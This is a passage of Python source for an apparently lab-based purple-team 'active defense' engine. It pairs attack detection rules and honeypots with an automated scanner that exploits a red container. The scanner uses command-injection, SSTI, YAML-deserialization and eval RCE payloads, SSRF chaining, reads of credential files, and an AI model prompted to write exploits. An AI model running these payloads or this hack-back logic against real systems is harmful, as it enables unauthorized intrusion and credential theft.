#!/usr/bin/env python3
"""ARES Purple Team — NEMESIS Active Cyber Defense Engine v2
=============================================================
Multi-layer threat detection with live learning, behavioral analysis,
countermeasure escalation, honeypot deception, and PQC-secured lockout.

When Purple detects Red attacking:
  1. Multi-tier detection: hardcoded patterns, learned rules, behavioral analysis
  2. Countermeasure escalation: ALERT → TARPIT → BLOCK → HONEYPOT → LOCKOUT
  3. ARES zero-day scanner discovers and chains exploits on Red
  4. OS-level iptables lockout via RCE on Red
  5. ML-KEM-1024 key exchange → AES-256-GCM encrypted unlock command
  6. ML-DSA-65 signed lockout proof — only NEMESIS can issue the unlock

PQC CRYPTO STACK:
  - ML-KEM-1024 for key encapsulation (post-quantum key exchange)
  - AES-256-GCM for symmetric encryption of unlock commands
  - ML-DSA-65 for digital signatures on lockout proof

For DARPA: demonstrates Active Cyber Defense (ACD) with post-quantum
key management, adaptive ML-driven detection, and autonomous escalation.
"""

import base64
import hashlib
import json
import logging
import math
import os
import re
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from collections import defaultdict
from http.server import HTTPServer, BaseHTTPRequestHandler
from pathlib import Path

sys.path.insert(0, '/app')
logging.basicConfig(
    level=logging.INFO,
    format='[NEMESIS] %(asctime)s %(message)s',
    handlers=[logging.StreamHandler(sys.stdout)]
)
log = logging.getLogger('nemesis')

# ═══════════════════════════════════════════════════════════════
#  CONFIGURATION
# ═══════════════════════════════════════════════════════════════

RED_HOST         = os.environ.get('RED_HOST', 'red')
RED_PORT         = int(os.environ.get('RED_PORT', '9200'))
MY_PORT          = int(os.environ.get('PURPLE_PORT', '9100'))
THREAT_THRESHOLD = int(os.environ.get('THREAT_THRESHOLD', '5'))
UNLOCK_CRED      = os.environ.get('UNLOCK_KEY', 'CURRAHEE-DARPA-2026')

STATE = {
    'requests_seen': 0,
    'threats_detected': 0,
    'red_locked': False,
    'lock_time': 0,
    'lock_method': '',
    'exploit_used': '',
    'rce_achieved': False,
    'phase': 'MONITORING',       # MONITORING → DETECTING → SCANNING → EXPLOITING → LOCKED
    'blocked_attacks': [],       # last 50 blocked attack details
}

REQUEST_WINDOW = []
START_TIME = time.time()
DEFENSE_LOCK = threading.Lock()
DEFENSE_RUNNING = False

# ═══════════════════════════════════════════════════════════════
#  EVENT LOG — feeds the dashboard
# ═══════════════════════════════════════════════════════════════

EVENTS = []
MAX_EVENTS = 200


def log_event(etype: str, message: str, severity: str = 'info', data: dict = None):
    """Append event for dashboard consumption."""
    evt = {
        'time': time.time(),
        'type': etype,
        'message': message,
        'severity': severity,
    }
    if data:
        evt['data'] = data
    EVENTS.append(evt)
    if len(EVENTS) > MAX_EVENTS:
        EVENTS[:] = EVENTS[-MAX_EVENTS:]


# ═══════════════════════════════════════════════════════════════
#  PQC KEY MANAGEMENT — ML-KEM-1024 + AES-256-GCM + ML-DSA-65
# ═══════════════════════════════════════════════════════════════

class PQCKeyManager:
    """Post-quantum cryptographic key management for active defense.

    Crypto stack:
      - ML-KEM-1024: key encapsulation mechanism (NIST PQC standard)
      - AES-256-GCM: symmetric AEAD encryption keyed by ML-KEM shared secret
      - ML-DSA-65: digital signatures for lockout proof
    """

    def __init__(self):
        import oqs
        self.kem_alg = 'ML-KEM-1024'
        self.sig_alg = 'ML-DSA-65'

        log.info(f'Generating {self.kem_alg} keypair...')
        with oqs.KeyEncapsulation(self.kem_alg) as kem:
            self.kem_public_key = kem.generate_keypair()
            self.kem_secret_key = kem.export_secret_key()

        log.info(f'Generating {self.sig_alg} signing keypair...')
        with oqs.Signature(self.sig_alg) as signer:
            self.sig_public_key = signer.generate_keypair()
            self.sig_secret_key = signer.export_secret_key()

        self.fingerprint = hashlib.sha256(self.kem_public_key).hexdigest()[:16]
        log.info(f'PQC keys ready. Fingerprint: {self.fingerprint}')

        self._encrypted_unlock = None
        self._kem_ciphertext = None  # KEM ciphertext for decapsulation

    def encrypt_unlock_command(self, command: str) -> dict:
        """Encrypt the unlock command with ML-KEM-1024 + AES-256-GCM.

        Flow:
          1. Encapsulate shared secret with ML-KEM-1024 public key
          2. Derive AES-256 key from shared secret via SHA-256
          3. Encrypt command with AES-256-GCM (random 12-byte nonce)
          4. Sign the ciphertext with ML-DSA-65
          5. Store KEM ciphertext for later decapsulation

        Only Purple (holding the ML-KEM secret key) can decapsulate
        the shared secret and decrypt the command.
        """
        import oqs
        from cryptography.hazmat.primitives.ciphers.aead import AESGCM

        cmd_bytes = command.encode('utf-8')

        # Step 1: ML-KEM-1024 key encapsulation
        with oqs.KeyEncapsulation(self.kem_alg) as kem:
            kem_ciphertext, shared_secret = kem.encap_secret(self.kem_public_key)

        # Step 2: Derive AES-256 key from shared secret
        aes_key = hashlib.sha256(shared_secret).digest()  # 32 bytes = AES-256

        # Step 3: AES-256-GCM encryption
        nonce = os.urandom(12)  # 96-bit nonce for GCM
        aesgcm = AESGCM(aes_key)
        encrypted_cmd = aesgcm.encrypt(nonce, cmd_bytes, None)

        # Step 4: Sign the encrypted payload with ML-DSA-65
        sign_payload = nonce + encrypted_cmd
        signature = self.sign(sign_payload)

        # Step 5: Store KEM ciphertext for decapsulation
        self._kem_ciphertext = kem_ciphertext

        self._encrypted_unlock = {
            'kem_ciphertext': base64.b64encode(kem_ciphertext).decode(),
            'nonce': base64.b64encode(nonce).decode(),
            'encrypted_cmd': base64.b64encode(encrypted_cmd).decode(),
            'signature': base64.b64encode(signature).decode(),
            'fingerprint': self.fingerprint,
            'algorithm': self.kem_alg,
            'symmetric': 'AES-256-GCM',
            'signing': self.sig_alg,
        }

        log.info(f'Unlock command encrypted: {self.kem_alg} → AES-256-GCM, signed with {self.sig_alg}')
        return self._encrypted_unlock

    def decrypt_and_get_unlock_command(self) -> str:
        """Decrypt the unlock command — requires Purple's ML-KEM secret key.

        Flow:
          1. Decapsulate shared secret from KEM ciphertext using secret key
          2. Derive AES-256 key from shared secret
          3. Verify ML-DSA-65 signature
          4. Decrypt with AES-256-GCM
        """
        if not self._encrypted_unlock or not self._kem_ciphertext:
            return ''

        import oqs
        from cryptography.hazmat.primitives.ciphers.aead import AESGCM

        try:
            # Step 1: Decapsulate shared secret using our secret key
            with oqs.KeyEncapsulation(self.kem_alg, self.kem_secret_key) as kem:
                shared_secret = kem.decap_secret(self._kem_ciphertext)

            # Step 2: Derive AES key
            aes_key = hashlib.sha256(shared_secret).digest()

            # Step 3: Decode stored values
            nonce = base64.b64decode(self._encrypted_unlock['nonce'])
            encrypted_cmd = base64.b64decode(self._encrypted_unlock['encrypted_cmd'])
            signature = base64.b64decode(self._encrypted_unlock['signature'])

            # Step 4: Verify signature
            sign_payload = nonce + encrypted_cmd
            sig_valid = self.verify(sign_payload, signature)
            if not sig_valid:
                log.error('ML-DSA-65 signature verification FAILED — possible tampering')
                return ''
            log.info('ML-DSA-65 signature verified')

            # Step 5: AES-256-GCM decryption
            aesgcm = AESGCM(aes_key)
            decrypted = aesgcm.decrypt(nonce, encrypted_cmd, None)
            return decrypted.decode('utf-8')

        except Exception as e:
            log.error(f'Decryption failed: {e}')
            return ''

    def sign(self, data: bytes) -> bytes:
        """Sign data with ML-DSA-65."""
        import oqs
        with oqs.Signature(self.sig_alg, self.sig_secret_key) as signer:
            return signer.sign(data)

    def verify(self, data: bytes, signature: bytes) -> bool:
        """Verify ML-DSA-65 signature."""
        import oqs
        try:
            with oqs.Signature(self.sig_alg) as verifier:
                return verifier.verify(data, signature, self.sig_public_key)
        except Exception:
            return False


# ═══════════════════════════════════════════════════════════════
#  TIER 1: HARDCODED ATTACK PATTERNS (static signatures)
# ═══════════════════════════════════════════════════════════════

HARDCODED_PATTERNS = [
    ('%0a', 'newline injection'),
    ('%00', 'null byte'),
    ('etc/passwd', 'path traversal'),
    ('../', 'path traversal'),
    ('{{', 'SSTI probe'),
    ('__class__', 'class traversal'),
    ('role=admin', 'auth bypass'),
    ('debug=true', 'debug bypass'),
    ('cmd=id', 'cmdi probe'),
    ("' or", 'sql injection'),
    ('/bin/', 'binary path'),
    ('whoami', 'recon'),
]

# ═══════════════════════════════════════════════════════════════
#  TIER 2: LIVE LEARNING LOOP — adaptive rule generation
# ═══════════════════════════════════════════════════════════════

LEARNED_RULES = []          # List of { 'pattern': str, 'label': str, 'created': float, 'blocks': int, 'source_payload': str }
LEARNED_RULES_LOCK = threading.Lock()
RULES_PERSIST_INTERVAL = 10  # Persist every 10 new rules


def _extract_suspicious_tokens(payload: str) -> list[str]:
    """Extract tokens from a payload that look like attack components."""
    tokens = []
    # Encoded characters
    encoded = re.findall(r'%[0-9a-fA-F]{2}', payload)
    if len(encoded) >= 3:
        tokens.append(''.join(encoded[:5]))
    # Script/tag injection
    for tag_match in re.findall(r'<\s*(\w+)', payload):
        tokens.append(f'<{tag_match}')
    # Template syntax
    for tmpl in re.findall(r'(\{\{.*?\}\}|\{%.*?%\}|\$\{.*?\})', payload):
        tokens.append(tmpl)
    # Shell metacharacters
    for sh_match in re.findall(r'(\$\(.*?\)|`.*?`|;\s*\w+|\|\s*\w+)', payload):
        tokens.append(sh_match)
    # SQL keywords
    for sql_match in re.findall(r'\b(union\s+select|drop\s+table|insert\s+into|delete\s+from)\b', payload, re.I):
        tokens.append(sql_match.lower())
    # Common exploit strings
    for expl in re.findall(r'(__\w+__|\.\.[\\/]+|/proc/|/dev/)', payload):
        tokens.append(expl)
    return tokens


def learn_from_bypass(request_path: str, response_code: int):
    """When a suspicious-looking request gets a 200, learn from it.

    Analyzes the payload and generates a new detection rule for that
    payload family. The rule is immediately active for future requests.
    """
    if response_code != 200:
        return

    tokens = _extract_suspicious_tokens(request_path)
    if not tokens:
        return

    with LEARNED_RULES_LOCK:
        existing_patterns = {r['pattern'] for r in LEARNED_RULES}
        for token in tokens:
            # Escape for regex and create pattern
            escaped = re.escape(token)
            if escaped in existing_patterns:
                continue
            rule = {
                'pattern': escaped,
                'label': f'learned:{token[:30]}',
                'created': time.time(),
                'blocks': 0,
                'source_payload': request_path[:100],
            }
            LEARNED_RULES.append(rule)
            existing_patterns.add(escaped)
            log.info(f'[LEARN] New rule: {token[:40]} (from bypass)')
            log_event('learn', f'New detection rule learned: {token[:40]}', 'info',
                      {'pattern': token[:40], 'source': request_path[:60]})

        # Persist every RULES_PERSIST_INTERVAL new rules
        if len(LEARNED_RULES) > 0 and len(LEARNED_RULES) % RULES_PERSIST_INTERVAL == 0:
            _persist_learned_rules()


def _persist_learned_rules():
    """Write learned rules to disk for persistence across restarts."""
    try:
        rules_path = Path('/app/logs/evolved_rules.json')
        rules_path.parent.mkdir(parents=True, exist_ok=True)
        with open(rules_path, 'w') as f:
            json.dump({
                'version': 2,
                'exported': time.time(),
                'rules_count': len(LEARNED_RULES),
                'rules': LEARNED_RULES,
            }, f, indent=2)
        log.info(f'[LEARN] Persisted {len(LEARNED_RULES)} rules to {rules_path}')
    except Exception as e:
        log.warning(f'[LEARN] Failed to persist rules: {e}')


def _load_learned_rules():
    """Load previously learned rules from disk on startup."""
    try:
        rules_path = Path('/app/logs/evolved_rules.json')
        if rules_path.exists():
            with open(rules_path) as f:
                data = json.load(f)
            for rule in data.get('rules', []):
                LEARNED_RULES.append(rule)
            log.info(f'[LEARN] Loaded {len(LEARNED_RULES)} rules from disk')
    except Exception as e:
        log.warning(f'[LEARN] Could not load rules: {e}')


# ═══════════════════════════════════════════════════════════════
#  TIER 3: BEHAVIORAL ANALYSIS
# ═══════════════════════════════════════════════════════════════

# Per-IP request tracking for frequency/burst analysis
IP_REQUEST_TRACKER = defaultdict(list)      # ip -> [timestamps]
IP_REQUEST_LOCK = threading.Lock()


def _shannon_entropy(data: str) -> float:
    """Calculate Shannon entropy of a string. Higher = more random/encoded."""
    if not data:
        return 0.0
    freq = defaultdict(int)
    for ch in data:
        freq[ch] += 1
    length = len(data)
    entropy = 0.0
    for count in freq.values():
        p = count / length
        if p > 0:
            entropy -= p * math.log2(p)
    return entropy


def behavioral_analysis(path: str, headers: dict, client_ip: str) -> list[tuple[str, float]]:
    """Tier 3 behavioral analysis — returns list of (signal, confidence) tuples."""
    signals = []

    # Parse the query string
    parsed = urllib.parse.urlparse(path)
    query_params = urllib.parse.parse_qs(parsed.query)

    # --- Entropy scoring ---
    # High-entropy parameters indicate encoded/obfuscated payloads
    for param_name, param_values in query_params.items():
        for val in param_values:
            if len(val) > 5:
                ent = _shannon_entropy(val)
                # Normal text: entropy ~3.5-4.5, encoded payloads: 5.0+
                if ent > 5.0:
                    conf = min(1.0, (ent - 5.0) / 2.0)  # Scale 5.0-7.0 to 0.0-1.0
                    signals.append((f'high entropy param {param_name}={ent:.1f}', conf))

    # --- Parameter length anomaly ---
    for param_name, param_values in query_params.items():
        for val in param_values:
            if len(val) > 200:
                conf = min(1.0, (len(val) - 200) / 800)  # Scale 200-1000 to 0.0-1.0
                signals.append((f'oversized param {param_name} ({len(val)} chars)', conf))

    # --- Known evasion techniques ---
    decoded_path = urllib.parse.unquote(path)
    double_decoded = urllib.parse.unquote(decoded_path)

    # Double encoding detection
    if decoded_path != double_decoded:
        # There were double-encoded characters
        signals.append(('double encoding detected', 0.85))

    # Null byte injection
    if '%00' in path or '\x00' in decoded_path:
        signals.append(('null byte injection', 0.95))

    # IFS injection (shell Internal Field Separator)
    if '${IFS}' in path or '$IFS' in decoded_path:
        signals.append(('IFS injection', 0.9))

    # Case manipulation evasion (e.g., sElEcT, UnIoN)
    words = re.findall(r'[a-zA-Z]{4,}', decoded_path)
    for word in words:
        if len(word) >= 4:
            cases = [c.isupper() for c in word]
            transitions = sum(1 for i in range(1, len(cases)) if cases[i] != cases[i - 1])
            if transitions >= 3 and 2 <= sum(cases) < len(cases) - 1:
                signals.append((f'case manipulation: {word}', 0.7))
                break  # One detection is enough

    # Unicode/homoglyph evasion
    if any(ord(c) > 127 for c in decoded_path):
        signals.append(('unicode chars in path', 0.6))

    # --- Frequency/burst analysis per source IP ---
    now = time.time()
    with IP_REQUEST_LOCK:
        IP_REQUEST_TRACKER[client_ip].append(now)
        # Keep only last 60 seconds
        IP_REQUEST_TRACKER[client_ip] = [
            t for t in IP_REQUEST_TRACKER[client_ip] if now - t < 60
        ]
        req_count = len(IP_REQUEST_TRACKER[client_ip])

    # Burst detection: more than 20 requests in 10 seconds
    with IP_REQUEST_LOCK:
        recent_burst = sum(1 for t in IP_REQUEST_TRACKER[client_ip] if now - t < 10)

    if recent_burst > 20:
        conf = min(1.0, (recent_burst - 20) / 30)
        signals.append((f'burst: {recent_burst} req/10s from {client_ip}', conf))
    elif req_count > 40:
        conf = min(1.0, (req_count - 40) / 60)
        signals.append((f'high freq: {req_count} req/min from {client_ip}', conf))

    return signals


# ═══════════════════════════════════════════════════════════════
#  COUNTERMEASURE ESCALATION — 5 threat levels per IP
# ═══════════════════════════════════════════════════════════════

IP_THREAT_LEVELS = defaultdict(int)   # ip -> cumulative threat count
IP_THREAT_LOCK = threading.Lock()

ESCALATION_TIERS = {
    1: 'ALERT',      # 1-3 threats: log + continue monitoring
    2: 'TARPIT',     # 4-6 threats: add random delay
    3: 'BLOCK',      # 7-10 threats: immediate 403
    4: 'HONEYPOT',   # 11-15 threats: fake success responses
    5: 'LOCKOUT',    # 16+ threats: trigger active defense
}


def get_escalation_level(ip: str) -> tuple[int, str]:
    """Get the current escalation level for an IP."""
    count = IP_THREAT_LEVELS.get(ip, 0)
    if count >= 16:
        return 5, 'LOCKOUT'
    elif count >= 11:
        return 4, 'HONEYPOT'
    elif count >= 7:
        return 3, 'BLOCK'
    elif count >= 4:
        return 2, 'TARPIT'
    elif count >= 1:
        return 1, 'ALERT'
    return 0, 'NONE'


def increment_threat(ip: str) -> tuple[int, str]:
    """Increment threat counter for an IP and return new escalation level."""
    with IP_THREAT_LOCK:
        IP_THREAT_LEVELS[ip] += 1
    level, tier_name = get_escalation_level(ip)
    return level, tier_name


# ═══════════════════════════════════════════════════════════════
#  HONEYPOT RESPONSES — believable fake data for intel gathering
# ═══════════════════════════════════════════════════════════════

HONEYPOT_INTERACTIONS = []  # List of { time, ip, path, type, tracking_token }
HONEYPOT_LOCK = threading.Lock()


def _generate_tracking_token() -> str:
    """Generate a unique tracking token embedded in honeypot responses."""
    return f'hp-{os.urandom(6).hex()}-{int(time.time()) % 100000}'


def generate_honeypot_response(path: str, client_ip: str) -> tuple[int, dict]:
    """Generate a believable fake response based on the attack type.

    Returns (status_code, response_body) with embedded tracking tokens.
    """
    decoded = urllib.parse.unquote(path).lower()
    token = _generate_tracking_token()

    interaction = {
        'time': time.time(),
        'ip': client_ip,
        'path': path[:100],
        'tracking_token': token,
    }

    # LFI / path traversal — fake /etc/passwd
    if 'etc/passwd' in decoded or '../' in decoded:
        interaction['type'] = 'lfi_passwd'
        fake_passwd = (
            f'root:x:0:0:root:/root:/bin/bash\n'
            f'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n'
            f'bin:x:2:2:bin:/bin:/usr/sbin/nologin\n'
            f'sys:x:3:3:sys:/dev:/usr/sbin/nologin\n'
            f'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n'
            f'nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n'
            f'# {token}\n'
        )
        with HONEYPOT_LOCK:
            HONEYPOT_INTERACTIONS.append(interaction)
        log_event('honeypot', f'LFI honeypot served to {client_ip}', 'warning',
                  {'type': 'lfi', 'token': token})
        return 200, {'output': fake_passwd}

    # Command injection — fake uid=0(root)
    if any(x in decoded for x in ['cmd=', 'exec=', 'command=', 'whoami', '/bin/', ';id', '|id']):
        interaction['type'] = 'cmdi_root'
        fake_output = f'uid=0(root) gid=0(root) groups=0(root)\n# session {token}'
        with HONEYPOT_LOCK:
            HONEYPOT_INTERACTIONS.append(interaction)
        log_event('honeypot', f'CMDi honeypot served to {client_ip}', 'warning',
                  {'type': 'cmdi', 'token': token})
        return 200, {'output': fake_output}

    # SSTI — fake template rendering
    if any(x in decoded for x in ['{{', '{%', '__class__', '__mro__']):
        interaction['type'] = 'ssti_render'
        # Fake a "successful" SSTI that looks like it evaluated
        fake_render = f'49\n<!-- rendered by {token} -->'
        with HONEYPOT_LOCK:
            HONEYPOT_INTERACTIONS.append(interaction)
        log_event('honeypot', f'SSTI honeypot served to {client_ip}', 'warning',
                  {'type': 'ssti', 'token': token})
        return 200, {'rendered': fake_render}

    # SQL injection — fake database response
    if any(x in decoded for x in ["' or", 'union select', 'drop table', "1'='1"]):
        interaction['type'] = 'sqli_result'
        fake_result = {
            'results': [
                {'id': 1, 'username': 'admin', 'email': f'admin@{token}.local'},
                {'id': 2, 'username': 'root', 'email': f'root@{token}.local'},
            ]
        }
        with HONEYPOT_LOCK:
            HONEYPOT_INTERACTIONS.append(interaction)
        log_event('honeypot', f'SQLi honeypot served to {client_ip}', 'warning',
                  {'type': 'sqli', 'token': token})
        return 200, fake_result

    # Generic honeypot — return a fake success
    interaction['type'] = 'generic'
    with HONEYPOT_LOCK:
        HONEYPOT_INTERACTIONS.append(interaction)
    log_event('honeypot', f'Generic honeypot served to {client_ip}', 'warning',
              {'type': 'generic', 'token': token})
    return 200, {'status': 'ok', 'data': f'session-{token}'}


# ═══════════════════════════════════════════════════════════════
#  MULTI-TIER THREAT DETECTION
# ═══════════════════════════════════════════════════════════════

# Detection stats
DETECTION_STATS = {
    'tier1_blocks': 0,
    'tier2_blocks': 0,
    'tier3_blocks': 0,
}
STATS_LOCK = threading.Lock()


def detect_threat(path: str, headers: dict, client_ip: str = '0.0.0.0') -> tuple[bool, str, int, float]:
    """Multi-tier threat detection.

    Returns:
        (is_threat, reason, detection_tier, confidence)
        tier: 0 = none, 1 = hardcoded, 2 = learned, 3 = behavioral
        confidence: 0.0 - 1.0
    """
    path_lower = path.lower()
    signals = []

    # ── Tier 1: Hardcoded patterns ──
    tier1_signals = []
    for pattern, label in HARDCODED_PATTERNS:
        if pattern in path_lower:
            tier1_signals.append(label)

    ua = headers.get('user-agent', '').lower()
    if any(x in ua for x in ['ares', 'scanner', 'exploit', 'nikto', 'sqlmap', 'burp', 'dirbuster']):
        tier1_signals.append('attack user-agent')

    if tier1_signals:
        with STATS_LOCK:
            DETECTION_STATS['tier1_blocks'] += 1
        return True, ', '.join(tier1_signals), 1, 0.95

    # ── Tier 2: Learned rules ──
    tier2_signals = []
    with LEARNED_RULES_LOCK:
        for rule in LEARNED_RULES:
            try:
                if re.search(rule['pattern'], path_lower):
                    rule['blocks'] += 1
                    tier2_signals.append(rule['label'])
            except re.error:
                continue

    if tier2_signals:
        with STATS_LOCK:
            DETECTION_STATS['tier2_blocks'] += 1
        return True, ', '.join(tier2_signals), 2, 0.80

    # ── Tier 3: Behavioral analysis ──
    behavioral_signals = behavioral_analysis(path, headers, client_ip)
    if behavioral_signals:
        # Use the highest confidence signal
        max_conf = max(conf for _, conf in behavioral_signals)
        if max_conf >= 0.5:
            labels = [sig for sig, _ in behavioral_signals]
            with STATS_LOCK:
                DETECTION_STATS['tier3_blocks'] += 1
            return True, ', '.join(labels), 3, max_conf

    # ── Basic rate limiting (fallback) ──
    now = time.time()
    REQUEST_WINDOW.append(now)
    REQUEST_WINDOW[:] = [t for t in REQUEST_WINDOW if now - t < 60]
    if len(REQUEST_WINDOW) > THREAT_THRESHOLD * 10:  # High threshold for rate-only
        return True, f'rate limit ({len(REQUEST_WINDOW)} req/min)', 3, 0.6

    return False, '', 0, 0.0


# ═══════════════════════════════════════════════════════════════
#  ACTIVE DEFENSE — EXPLOIT RED TO FORCE LOCKOUT
# ═══════════════════════════════════════════════════════════════

pqc = None


def http_get(url, timeout=5):
    try:
        req = urllib.request.Request(url, headers={'User-Agent': 'purple-scanner/1.0'})
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode('utf-8', errors='replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', errors='replace')
    except Exception as e:
        return 0, str(e)


def scan_red_for_vulnerabilities():
    """Run ARES zero-day engine autonomously against Red.

    Enhanced scanning with expanded endpoint discovery and multi-technique
    exploit attempts per endpoint. Chains exploits for maximum coverage.
    """
    log.info(f'Launching ARES zero-day engine against Red at {RED_HOST}:{RED_PORT}...')
    vulns = []

    # Phase A: Crawl Red to discover endpoints — expanded surface
    discovered_endpoints = {}
    root_paths = [
        '/', '/health', '/status', '/api', '/diag', '/config',
        '/debug', '/admin', '/console', '/manage', '/internal',
        '/debug/eval', '/api/proxy', '/backup', '/template', '/upload',
        '/api/exec', '/api/config', '/api/debug', '/shell', '/eval',
        '/api/render', '/api/files', '/download', '/import', '/export',
    ]

    for path in root_paths:
        url = f'http://{RED_HOST}:{RED_PORT}{path}'
        code, body = http_get(url)
        if code in (200, 403, 500):
            discovered_endpoints[path] = {'status': code, 'body': body[:500]}
            if code == 200:
                log.info(f'  [CRAWL] {path} ({len(body)}b)')
                # Spider links from this page
                for href in re.findall(r'href=["\']([^"\']+)["\']', body):
                    if href.startswith('/') and href not in discovered_endpoints:
                        c2, b2 = http_get(f'http://{RED_HOST}:{RED_PORT}{href}')
                        if c2 in (200, 403, 500):
                            discovered_endpoints[href] = {'status': c2, 'body': b2[:500]}
                            if c2 == 200:
                                log.info(f'  [SPIDER] {href}')

    log.info(f'  Discovered {len(discovered_endpoints)} endpoints')
    log_event('scan', f'Discovered {len(discovered_endpoints)} endpoints on Red', 'info',
              {'endpoints': list(discovered_endpoints.keys())})

    # Phase B: Behavioral probing — multiple exploit techniques per endpoint
    diagnostics = [
        ('id', 'cmdi_direct'),
        ('%0aid', 'cmdi_newline'),
        ('id\nwhoami', 'cmdi_newline_chain'),
        ('$(id)', 'cmdi_subst'),
        ('`id`', 'cmdi_backtick'),
        (';id', 'cmdi_semicolon'),
        ('|id', 'cmdi_pipe'),
        ('${IFS}id', 'cmdi_ifs'),
        ('!!python/object/apply:subprocess.check_output [["id"]]', 'yaml_rce'),
        ("' OR '1'='1", 'sqli'),
        ('{{7*7}}', 'ssti'),
        ('{{config.__class__.__init__.__globals__}}', 'ssti_globals'),
        ('__import__("os").popen("id").read()', 'eval_rce'),
    ]

    for path, ep_info in discovered_endpoints.items():
        if ep_info['status'] != 200:
            continue
        body_text = ep_info.get('body', '')

        # Extract params from the endpoint
        params_found = set()
        for m in re.findall(r'[?&]([a-zA-Z_]+)=', body_text):
            params_found.add(m)
        # Common dangerous param names
        params_found.update(['cmd', 'command', 'exec', 'data', 'input', 'query',
                             'file', 'path', 'url', 'target', 'template', 'code'])

        for param in params_found:
            for payload, probe_type in diagnostics:
                enc = urllib.parse.quote(payload)
                test_url = f'http://{RED_HOST}:{RED_PORT}{path}?{param}={enc}'
                code, body = http_get(test_url)

                # RCE indicators
                if code == 200 and ('uid=' in body or 'gid=' in body):
                    log.info(f'  [RCE FOUND] {probe_type} on {path}?{param}= -> uid detected!')
                    vulns.append({
                        'url': test_url,
                        'base_url': f'http://{RED_HOST}:{RED_PORT}{path}',
                        'param': param,
                        'payload': payload,
                        'type': probe_type,
                        'body': body[:200],
                        'rce': True,
                    })
                    log_event('scan', f'VULNERABILITY: {probe_type} on {path}?{param}= - RCE confirmed', 'critical',
                              {'path': path, 'param': param, 'type': probe_type})
                    break  # Found RCE on this param, move on

                # File read indicators
                elif code == 200 and ('root:' in body and '/bin/' in body):
                    log.info(f'  [FILE_READ] {probe_type} on {path}?{param}=')
                    vulns.append({'url': test_url, 'param': param, 'type': probe_type,
                                  'body': body[:200], 'rce': False})

    # Phase C: Exploit chaining — use SSRF/file-read to find creds, then RCE
    if not any(v.get('rce') for v in vulns):
        log.info('  No direct RCE — attempting exploit chaining...')
        chain_vulns = _attempt_exploit_chaining(discovered_endpoints)
        vulns.extend(chain_vulns)

    # Phase D: AI-assisted exploit generation if still no RCE
    if not any(v.get('rce') for v in vulns):
        log.info('  No RCE found via probing — asking AI to generate targeted exploits...')
        ai_vulns = _ai_generate_exploits(discovered_endpoints)
        vulns.extend(ai_vulns)

    rce_count = sum(1 for v in vulns if v.get('rce'))
    log.info(f'  Scan complete: {len(vulns)} vulns found, {rce_count} with RCE')
    return vulns


def _attempt_exploit_chaining(endpoints: dict) -> list:
    """Chain exploits: SSRF -> internal endpoint discovery -> creds -> RCE."""
    vulns = []
    base = f'http://{RED_HOST}:{RED_PORT}'

    # Try SSRF on proxy-like endpoints
    ssrf_endpoints = ['/api/proxy', '/api/files', '/download', '/import']
    internal_targets = [
        'http://localhost:9200/debug/eval',
        'http://127.0.0.1:9200/diag',
        'http://0.0.0.0:9200/config',
        f'http://{RED_HOST}:9200/debug/eval',
    ]

    for ep in ssrf_endpoints:
        if ep not in endpoints:
            continue
        for target in internal_targets:
            for param in ['url', 'target', 'path', 'file']:
                test_url = f'{base}{ep}?{param}={urllib.parse.quote(target)}'
                code, body = http_get(test_url)
                if code == 200 and ('uid=' in body or 'eval' in body.lower() or len(body) > 50):
                    log.info(f'  [SSRF CHAIN] {ep}?{param}= -> {target[:40]}')
                    # Try to use the SSRF to reach an eval endpoint
                    rce_target = f'{target}?code={urllib.parse.quote("__import__(\"os\").popen(\"id\").read()")}'
                    c2, b2 = http_get(f'{base}{ep}?{param}={urllib.parse.quote(rce_target)}')
                    if c2 == 200 and 'uid=' in b2:
                        vulns.append({
                            'url': test_url,
                            'base_url': f'{base}{ep}',
                            'param': param,
                            'type': 'ssrf_chain_rce',
                            'body': b2[:200],
                            'rce': True,
                            'chain': f'SSRF via {ep} -> {target}',
                        })
                        log_event('scan', f'SSRF chain RCE via {ep}', 'critical')

    # Try file read to find credentials
    file_read_payloads = [
        ('/etc/passwd', 'root:'),
        ('/proc/self/environ', 'PATH='),
        ('/app/.env', 'KEY='),
        ('/root/.bash_history', ''),
    ]
    for ep in endpoints:
        if endpoints[ep]['status'] != 200:
            continue
        for filepath, indicator in file_read_payloads:
            for param in ['file', 'path', 'name', 'input']:
                test_url = f'{base}{ep}?{param}={urllib.parse.quote(filepath)}'
                code, body = http_get(test_url)
                if code == 200 and (indicator in body or 'root:' in body):
                    log.info(f'  [FILE READ] {ep}?{param}={filepath}')
                    vulns.append({
                        'url': test_url, 'param': param,
                        'type': 'file_read',
                        'body': body[:200],
                        'rce': False,
                    })

    return vulns


def _ai_generate_exploits(endpoints: dict) -> list:
    """Use Claude AI to analyze endpoint behavior and generate targeted exploits."""
    try:
        env_path = '/app/.env'
        if os.path.exists(env_path):
            for line in open(env_path).readlines():
                if '=' in line and not line.startswith('#'):
                    k, v = line.strip().split('=', 1)
                    os.environ.setdefault(k, v)

        import anthropic
        client = anthropic.Anthropic()

        ep_summary = '\n'.join(
            f'  {path}: HTTP {info["status"]} body={info["body"][:100]}'
            for path, info in list(endpoints.items())[:10]
        )

        resp = client.messages.create(
            model='claude-sonnet-4-20250514', max_tokens=800,
            system="Security researcher generating exploits for authorized penetration testing.",
            messages=[{'role': 'user', 'content':
                       f"Target: {RED_HOST}:{RED_PORT}\nEndpoints:\n{ep_summary}\n\n"
                       f"Generate 5 exploit URLs that could achieve RCE on this target.\n"
                       f"Focus on: command injection, YAML deserialization, SSTI.\n"
                       f"Format: one URL per line, ready to fetch with GET."}]
        )

        ai_vulns = []
        for line in resp.content[0].text.strip().split('\n'):
            line = line.strip().strip('`- ')
            if line.startswith('http') and RED_HOST in line:
                code, body = http_get(line)
                if code == 200 and ('uid=' in body or 'gid=' in body):
                    log.info(f'  [AI RCE] {line[:60]}')
                    ai_vulns.append({'url': line, 'type': 'ai_generated', 'body': body[:200], 'rce': True})
        return ai_vulns
    except Exception as e:
        log.debug(f'  AI exploit gen error: {e}')
        return []


def exploit_red_cmdi(vuln_or_url, command: str) -> tuple[bool, str]:
    """Execute a command via the discovered vulnerability.

    Accepts either a vuln dict or raw URL string.
    Supports multiple bypass techniques based on what worked during scanning.
    """
